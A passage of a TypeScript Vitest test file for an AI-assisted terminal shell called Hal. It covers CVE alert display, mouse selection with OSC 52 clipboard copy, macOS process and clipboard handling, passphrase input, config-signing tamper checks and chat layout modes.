      expect(spinnerRaw.getCveDisplayMessage().length).toBeGreaterThanOrEqual(24)

      const topStripFn = (spinnerRaw as unknown as {
        formatFolderTabStrip: (items: Array<{ index: number, label: string, active: boolean }>, maxWidth: number, inverted?: boolean) => { middle: string } | null
      }).formatFolderTabStrip.bind(spinnerRaw)
      const activeKept = topStripFn([
        { index: 1, label: 'hal-workspace', active: true },
        { index: 2, label: 'other-project', active: false },
        { index: 3, label: 'logs-server', active: false }
      ], 48)
      expect(activeKept?.middle).toContain('1: hal-workspace')
      expect(activeKept?.middle).toContain('2: other-project')
      expect(activeKept?.middle).not.toContain('logs-server')

      spinnerRaw.setCveAlert(null)
      vi.useFakeTimers()
      try {
        spinnerRaw.setCveAlert('CVE: 5 high+ in lodash@4.17.20 -> fix: 4.17.21 • hal security cve list — extra details for wide terminals')
        vi.advanceTimersByTime(1050)
        expect(spinnerRaw.cveMarqueeOffset).toBeGreaterThan(0)
        spinnerRaw.setCveAlert(null)
      } finally {
        vi.useRealTimers()
      }

      spinnerRaw.thinking('Working')
      spinnerRaw.setCveAlert('short cve')
      spinnerRaw.hide()
      session.showInfoPopup()
      session.closeInfoPopup()

      fs.writeFileSync(statePath, JSON.stringify({
        version: 1,
        updatedAt: new Date().toISOString(),
        ignored: [],
        targets: {}
      }), 'utf8')
      raw.refreshCveStatusBar()
      expect(raw.cveStatusActive).toBe(false)
      expect(raw.cveNotice).toBeNull()

      // Missing dependency startup notice surfaces in status message area when no CVE findings exist
      const rawWithFormat = raw as unknown as {
        cveStartupNotice: string | null
        formatMissingToolNotice: (n: string | null) => string | null
        spinner: { say: (m: string, opts?: { color?: 'green' | 'orange' | 'red'; ttlMs?: number }) => void; getVoiceMessage: () => string | null }
      }
      rawWithFormat.cveStartupNotice = rawWithFormat.formatMissingToolNotice(
        'CVE checks: osv-scanner not found. Install osv-scanner with: brew install osv-scanner'
      )
      raw.refreshCveStatusBar()
      expect(raw.cveStatusActive).toBe(false)
      expect(raw.cveNotice).toBe('Missing osv-scanner (brew install osv-scanner)')
      rawWithFormat.spinner.say(rawWithFormat.cveStartupNotice!, { color: 'orange', ttlMs: 15000 })
      expect(rawWithFormat.spinner.getVoiceMessage()).toBe('Missing osv-scanner (brew install osv-scanner)')

      session.terminate()
    } finally {
      setHalDir(prevHalDir)
    }
  })

  it('supports mouse drag and right-click text selection and OSC 52 copy inside the chat overlay', async () => {
    const origIsTTY = process.stdout.isTTY
    Object.defineProperty(process.stdout, 'isTTY', { value: true, configurable: true })
    const written: string[] = []
    const writeSpy = vi.spyOn(process.stdout, 'write').mockImplementation((chunk: string | Uint8Array) => {
      written.push(typeof chunk === 'string' ? chunk : chunk.toString())
      return true
    })

    try {
      const { session, raw } = createSession(tmpDir, { managed: false, scrollMode: 'managed', statusBarPosition: 'top' })
      sessionsToCleanup.push(session)
      await session.start()

      raw.spinner.addChatPrompt('copy me please')
      raw.spinner.addChatResponse('hal response text')

      // Drag across "hal response" on row 5 (below 3-row pinned top tab bar + row 4 prompt)
      written.length = 0
      await session.handleInput('\x1b[<0;2;5M')
      await session.handleInput('\x1b[<32;13;5M')
      expect(raw.spinner.hasOverlaySelection()).toBe(true)
      expect(raw.spinner.getOverlaySelectionText()).toBe('hal response')
      expect(written.join('')).toContain('\x1b[7m')

      // Release copies "hal response" via OSC 52
      written.length = 0
      await session.handleInput('\x1b[<0;13;5m')
      const expectedB64 = Buffer.from('hal response', 'utf8').toString('base64')
      expect(written.join('')).toContain(`\x1b]52;c;${expectedB64}\x07`)
      expect(written.join('')).toContain(`\x1b]52;p;${expectedB64}\x07`)

      // Right-click copies active overlay selection and clears it
      written.length = 0
      await session.handleInput('\x1b[<2;10;5M')
      expect(written.join('')).toContain(`\x1b]52;c;${expectedB64}\x07`)
      expect(raw.spinner.hasOverlaySelection()).toBe(false)

      // Double-click selects word ("response") and copies on release
      written.length = 0
      await session.handleInput('\x1b[<0;8;5M\x1b[<0;8;5m')
      await session.handleInput('\x1b[<0;8;5M\x1b[<0;8;5m')
      expect(raw.spinner.getOverlaySelectionText()).toBe('response')
      const wordB64 = Buffer.from('response', 'utf8').toString('base64')
      expect(written.join('')).toContain(`\x1b]52;c;${wordB64}\x07`)

      // Triple-click selects whole line ("hal response text") and copies on release
      written.length = 0
      await session.handleInput('\x1b[<0;8;5M\x1b[<0;8;5m')
      expect(raw.spinner.getOverlaySelectionText()).toBe('hal response text')
      const lineB64 = Buffer.from('hal response text', 'utf8').toString('base64')
      expect(written.join('')).toContain(`\x1b]52;c;${lineB64}\x07`)

      session.terminate()
    } finally {
      writeSpy.mockRestore()
      Object.defineProperty(process.stdout, 'isTTY', { value: origIsTTY, configurable: true })
    }
  })

  it('validates darwin-specific process, async cache, vim signal, and clipboard codepaths', async () => {
    const origPlatform = process.platform
    const origMock = process.env.MOCK_LLM
    const origReal = process.env.REAL_LLM
    const killSpy = vi.spyOn(process, 'kill').mockImplementation(() => true)
    const onStateChange = vi.fn()
    const { session, raw } = createSession(tmpDir, { onStateChange })
    sessionsToCleanup.push(session)

    try {
      await session.start()
      Object.defineProperty(process, 'platform', { value: 'darwin', configurable: true })

      // Darwin running command in mock mode uses activeShellCommand
      process.env.MOCK_LLM = 'true'
      delete process.env.REAL_LLM
      raw.activeShellCommand = 'git status'
      expect(raw.getRunningCommand()).toBe('git status')

      // Switch to non-mock mode for real darwin process inspection + async caches
      delete process.env.MOCK_LLM
      process.env.REAL_LLM = 'true'
      raw.activeShellCommand = undefined
      raw.pendingRestoredCommand = 'npm test'
      expect(raw.getCachedRunningCommand()).toBe('npm test')
      raw.pendingRestoredCommand = undefined

      mockExecSyncImpl = (cmd: string) => {
        if (cmd.startsWith('pgrep -P')) return '111\n222\n'
        if (cmd.startsWith('ps -o args=')) return 'node server.js\n'
        if (cmd.startsWith('ps -o comm=')) return '/usr/local/bin/nvim\n'
        return ''
      }
      expect(raw.getRunningCommand()).toBe('node server.js')
      expect(raw.signalForegroundVimSave()).toBe(true)
      expect(killSpy).toHaveBeenCalledWith(222, 'SIGUSR1')

      // Async darwin caches: lsof cwd + pgrep/ps foreground program + idle transition
      raw.isActive = false
      raw.spinner.running('python3 app.py')
      mockExecFileImpl = (file, args, _opts, cb) => {
        if (file === 'lsof') {
          cb(null, 'p123\nn/darwin/cwd\n', '')
          return
        }
        if (file === 'pgrep') {
          cb(null, '222\n', '')
          return
        }
        if (file === 'ps' && args.includes('args=')) {
          cb(null, 'python3 app.py\n', '')
          return
        }
        if (file === 'ps' && args.includes('comm=')) {
          cb(null, 'python3\n', '')
          return
        }
        cb(null, '', '')
      }

      raw.cachedCwdAt = 0
      raw.cachedForegroundProgramAt = 0
      raw.cachedForegroundRunningAt = 0
      raw.getCachedCwd()
      raw.getCachedForegroundProgram()
      expect(raw.cachedCwd).toBe('/darwin/cwd')
      expect(raw.cachedForegroundProgram).toBe('app.py')
      expect(raw.isForegroundProcessRunning()).toBe(true)

      // Async refresh when child process exits clears cached program and idles spinner
      mockExecFileImpl = (file, _args, _opts, cb) => {
        if (file === 'pgrep') {
          cb(new Error('no children'), '', '')
          return
        }
        cb(null, '', '')
      }
      raw.cachedForegroundRunningAt = 0
      raw.refreshForegroundRunningAsync()
      expect(raw.cachedForegroundRunning).toBe(false)
      expect(raw.cachedForegroundProgram).toBeUndefined()
      expect(raw.spinner.getStatus()).toBe('Watching')

      raw.cachedForegroundProgram = 'stale'
      raw.spinner.running('python3 app.py')
      raw.refreshForegroundProgramAsync()
      expect(raw.cachedForegroundProgram).toBeUndefined()

      // syncTabTitle delegates to async darwin refreshers
      raw.syncTabTitle()

      // Darwin clipboard copy (pbcopy) and primary paste (pbpaste)
      mockExecFileImpl = (file, _args, _opts, cb) => {
        if (file === 'pbpaste') {
          cb(null, 'from-pbpaste', '')
          return
        }
        cb(null, '', '')
      }
      mockSpawn.mockImplementation(() => {
        const child = new EventEmitter() as EventEmitter & {
          stdin: EventEmitter & { end: ReturnType<typeof vi.fn> }
          kill: ReturnType<typeof vi.fn>
        }
        child.stdin = Object.assign(new EventEmitter(), { end: vi.fn() })
        child.kill = vi.fn()
        queueMicrotask(() => {
          child.emit('exit', 0)
        })
        return child
      })
      raw.copyTextToClipboard('copied-darwin')
      expect(mockSpawn).toHaveBeenCalledWith('pbcopy', [], expect.any(Object))
      await expect(raw.readExternalPrimarySelection()).resolves.toBe('from-pbpaste')

      session.terminate()
    } finally {
      mockExecSyncImpl = null
      mockExecFileImpl = null
      killSpy.mockRestore()
      Object.defineProperty(process, 'platform', { value: origPlatform, configurable: true })
      if (origMock === undefined) delete process.env.MOCK_LLM
      else process.env.MOCK_LLM = origMock
      if (origReal === undefined) delete process.env.REAL_LLM
      else process.env.REAL_LLM = origReal
    }
  })

  it('handles Ctrl+Shift+C copy shortcuts and suppresses unhandled Kitty/modifyOtherKeys sequences without leaking to PTY', async () => {
    const origIsTTY = process.stdout.isTTY
    Object.defineProperty(process.stdout, 'isTTY', { value: true, configurable: true })
    const written: string[] = []
    const writeSpy = vi.spyOn(process.stdout, 'write').mockImplementation((chunk: string | Uint8Array) => {
      written.push(typeof chunk === 'string' ? chunk : chunk.toString())
      return true
    })

    const { session, raw, pty } = createSession(tmpDir)
    sessionsToCleanup.push(session)

    try {
      await session.start()
      pty.write.mockClear()

      // 1. No active selection: Ctrl+Shift+C (\x1b[99:67;6u) and other unhandled CSI-u (\x1b[118:86;6u) do not leak to PTY
      await session.handleInput('\x1b[99:67;6u')
      await session.handleInput('\x1b[118:86;6u')
      await session.handleInput('\x1b[27;6;67~')
      expect(pty.write).not.toHaveBeenCalled()

      // 2. Active console selection: Ctrl+Shift+C copies selection via OSC 52 and clears selection
      pty.emitData('copyable console line\r\n')
      await new Promise<void>((resolve) => raw.terminal.write('', resolve))
      raw.selectionAnchor = { line: 0, col: 0 }
      raw.selectionEnd = { line: 0, col: 7 }
      raw.selectionDragged = true
      expect(raw.getActiveSelectionRange()).not.toBeNull()
      written.length = 0
      await session.handleInput('\x1b[99:67;6u')
      const consoleB64 = Buffer.from('Starting', 'utf8').toString('base64')
      expect(written.join('')).toContain(`\x1b]52;c;${consoleB64}\x07`)
      expect(raw.getActiveSelectionRange()).toBeNull()
      expect(pty.write).not.toHaveBeenCalled()

      // 3. Active chat overlay selection: Ctrl+Shift+C (\x1b[27;6;67~) copies overlay selection and clears it
      raw.spinner.openChatView('', 0)
      raw.spinner.addChatResponse('overlay copy target')
      raw.spinner.setOverlaySelection({ startRow: 2, startCol: 3, endRow: 2, endCol: 9 })
      written.length = 0
      await session.handleInput('\x1b[27;6;67~')
      expect(raw.spinner.hasOverlaySelection()).toBe(false)
      expect(pty.write).not.toHaveBeenCalled()

      session.terminate()
    } finally {
      writeSpy.mockRestore()
      Object.defineProperty(process.stdout, 'isTTY', { value: origIsTTY, configurable: true })
    }
  })

  it('survives binary PTY output without xterm console.error floods or WriteBuffer overflow crashes', async () => {
    const errorSpy = vi.spyOn(console, 'error').mockImplementation(() => {})
    const { session, raw, pty } = createSession(tmpDir)
    sessionsToCleanup.push(session)

    try {
      await session.start()
      expect(raw.terminal.options.logLevel).toBe('off')

      // Emit binary-like bytes with DEL, replacement chars, and malformed escapes
      pty.emitData('\xff\xfe\x7f\ufffd\x1b[\x7f\x1bPbinary-payload\x00\r\n')
      await new Promise((r) => setTimeout(r, 20))
      expect(errorSpy).not.toHaveBeenCalled()

      // Simulate xterm WriteBuffer overflow throwing synchronously
      const termWriteSpy = vi.spyOn(raw.terminal, 'write').mockImplementation(() => {
        throw new Error('write data discarded, maximum write buffer size exceeded')
      })
      raw.pendingTerminalWrites = 0
      expect(() => pty.emitData('overflow-chunk')).not.toThrow()
      expect(raw.pendingTerminalWrites).toBe(0)
      termWriteSpy.mockRestore()

      session.terminate()
    } finally {
      errorSpy.mockRestore()
    }
  })

  it('handles askSecret centered passphrase modal and startup signing tamper enforcement', async () => {
    const { session, raw } = createSession(tmpDir, {
      managed: false
    })
    sessionsToCleanup.push(session)
    await session.start()
    const writeSpy = vi.spyOn(raw.transport, 'write')

    // Test askSecret typing, backspace, and Enter
    const unlockPromise = session.askSecret('Unlock Key')
    await session.handleInput('a')
    await session.handleInput('b')
    await session.handleInput('\x7f')
    await session.handleInput('c')
    await session.handleInput('\r')
    expect(await unlockPromise).toBe('ac')
    expect(writeSpy.mock.calls.map(c => String(c[0])).join('')).toContain('Unlock Key')

    // Test askSecret Escape cancellation and Ctrl+C cancellation + ignored escape seq
    const cancelPromise = session.askSecret('Unlock Key')
    await session.handleInput('\x1b[A')
    await session.handleInput('\u001b')
    expect(await cancelPromise).toBeNull()

    const ctrlCPromise = session.askSecret('Unlock Key')
    await session.handleInput('\u0003')
    expect(await ctrlCPromise).toBeNull()

    // Test checkSigningStatusOnStartup when signing is enabled but tampered
    const cfgFile = path.join(tmpDir, 'config.yaml')
    fs.writeFileSync(cfgFile, 'security:\n  enabled: true\n  signing:\n    enabled: true\n    mode: enforce\n', 'utf8')
    const origHalConfig = process.env.HAL_CONFIG
    process.env.HAL_CONFIG = tmpDir
    try {
      raw.permissions = { auto_run: ['ls'] }
      raw.checkSigningStatusOnStartup()
      expect(raw.permissions.auto_run).toEqual([])

      fs.writeFileSync(cfgFile, 'security:\n  enabled: true\n  signing:\n    enabled: true\n    mode: warn\n', 'utf8')
      raw.permissions = { auto_run: ['ls'] }
      raw.checkSigningStatusOnStartup()
      expect(raw.permissions.auto_run).toEqual(['ls'])

      // promptStartupResign decline, cancel, error, and accept paths
      const confirmSpy = vi.spyOn(session, 'confirm').mockResolvedValueOnce(false)
      await raw.promptStartupResign({ security: { signing: { enabled: true } } })
      confirmSpy.mockResolvedValueOnce(true)
      const askSecretSpy = vi.spyOn(session, 'askSecret').mockResolvedValueOnce(null)
      await raw.promptStartupResign({ security: { signing: { enabled: true } } })
      // Error path when key is missing
      confirmSpy.mockResolvedValueOnce(true)
      askSecretSpy.mockResolvedValueOnce('some-pass')
      await raw.promptStartupResign({ security: { signing: { enabled: true, key_path: path.join(tmpDir, 'missing') } } })
      // Accept and successfully re-sign
      const { initSecuritySigning } = await import('../../src/signing')
      const { loadConfig, setConfigValue } = await import('../../src/config')
      const keyPath = path.join(tmpDir, 'security', 'signing_key')
      fs.writeFileSync(cfgFile, 'security:\n  enabled: true\npermissions:\n  auto_run:\n    - ls\n', 'utf8')
      initSecuritySigning({ halDir: tmpDir, configPath: cfgFile, keyPath, passphrase: 'shell-resign-pass' })
      confirmSpy.mockResolvedValueOnce(true)
      askSecretSpy.mockResolvedValueOnce('shell-resign-pass')
      raw.permissions = { auto_run: [] }
      await raw.promptStartupResign(loadConfig(cfgFile))
      expect(raw.permissions.auto_run).toEqual(['ls'])
      // /sign slash command when disabled, valid, and tampered
      const origCfgDisabled = fs.readFileSync(cfgFile, 'utf8')
      fs.writeFileSync(cfgFile, 'security:\n  enabled: true\n', 'utf8')
      expect(raw.handleSlashCommand('/sign')).toBe(true)
      fs.writeFileSync(cfgFile, origCfgDisabled, 'utf8')
      expect(raw.handleSlashCommand('/sign')).toBe(true)
      setConfigValue('permissions.auto_run', ['pwd'], cfgFile)
      confirmSpy.mockResolvedValueOnce(false)
      expect(raw.handleSlashCommand('/sign')).toBe(true)
      await new Promise(r => setTimeout(r, 10))
      confirmSpy.mockRestore()
      askSecretSpy.mockRestore()
    } finally {
      if (origHalConfig !== undefined) process.env.HAL_CONFIG = origHalConfig
      else delete process.env.HAL_CONFIG
    }
  })

  it('pushes console output when chat_dialog_mode is push (default) and overlaps when set to overlap', async () => {
    const cfgFile = path.join(tmpDir, 'config.yaml')
    fs.writeFileSync(cfgFile, 'shortcut: ctrl+space\nchat_dialog_mode: push\n', 'utf8')
    const { session, raw, pty } = createSession(tmpDir, {
      statusBarPosition: 'bottom'
    })
    raw.configPath = cfgFile
    raw.isActive = true
    const baseRows = raw.terminal.rows
    expect(baseRows).toBe(24 - raw.spinner.getBaseBarHeight())

    // Opening chat in push mode shrinks terminal & PTY rows to push console output up
    raw.spinner.openChatView()
    const expandedBarHeight = raw.spinner.getBarHeight()
    expect(expandedBarHeight).toBeGreaterThan(raw.spinner.getBaseBarHeight())
    expect(raw.terminal.rows).toBe(24 - expandedBarHeight)
    expect(pty.resize).toHaveBeenCalledWith(80, 24 - expandedBarHeight)

    // Top status bar in push mode also updates viewport rowOffset
    session.setStatusBarPosition('top')
    expect(raw.getViewportRowOffset()).toBe(expandedBarHeight)

    // Closing chat restores full terminal & PTY rows
    raw.spinner.collapseChat()
    expect(raw.terminal.rows).toBe(baseRows)
    expect(raw.getViewportRowOffset()).toBe(raw.spinner.getBaseBarHeight())

    // Switching to overlap mode keeps terminal rows unchanged while chat is open
    fs.writeFileSync(cfgFile, 'shortcut: ctrl+space\nchat_dialog_mode: overlap\n', 'utf8')
    const overlapBaseRows = raw.terminal.rows
    pty.resize.mockClear()
    raw.spinner.openChatView()
    expect(raw.terminal.rows).toBe(overlapBaseRows)
    expect(pty.resize).not.toHaveBeenCalled()
    raw.spinner.collapseChat()
  })

  it('formats and appends one-liner response stats to chat dialog history', async () => {
    const { formatResponseStats } = await import('../../src/shell')
    expect(formatResponseStats({ tokensIn: 142, tokensOut: 85, timeMs: 2320, ttftMs: 320 })).toBe(
      '42.5 tok/s • ttft 320ms • 142 in / 85 out • 2.3s'
    )
    expect(formatResponseStats({ tokensIn: 10, tokensOut: 20, timeMs: 500 })).toBe(
      '40.0 tok/s • 10 in / 20 out • 500ms'
    )
    expect(formatResponseStats({ tokensIn: 12, tokensOut: 0, timeMs: 1250, ttftMs: 1100 })).toBe(
      'ttft 1.10s • 12 in / 0 out • 1.3s'
    )
    expect(formatResponseStats({ tokensIn: 50, tokensOut: 100, timeMs: 3000, ttftMs: 500, evalDurationMs: 1000 })).toBe(
      '100.0 tok/s • ttft 500ms • 50 in / 100 out • 3.0s'
    )

    const { raw } = createSession(tmpDir)
    raw.isActive = true
    raw.spinner.openChatView()
    raw.isProcessing = true
    raw.isPersistentPromptMode = true

    vi.spyOn(raw.brain, 'think').mockImplementation(async function* (): AsyncGenerator<BrainEvent> {
      yield { type: 'content', value: 'Hello from Hal!' }
      yield { type: 'stats', tokensIn: 100, tokensOut: 50, timeMs: 1250, ttftMs: 250 }
    })

    await raw.processQuery('hi hal')

    const history = raw.spinner.getChatHistory()
    expect(history.some((line: string) => line.includes('Hello from Hal!'))).toBe(true)
    expect(history.some((line: string) => line.includes('50.0 tok/s • ttft 250ms • 100 in / 50 out • 1.3s'))).toBe(true)
  })
})
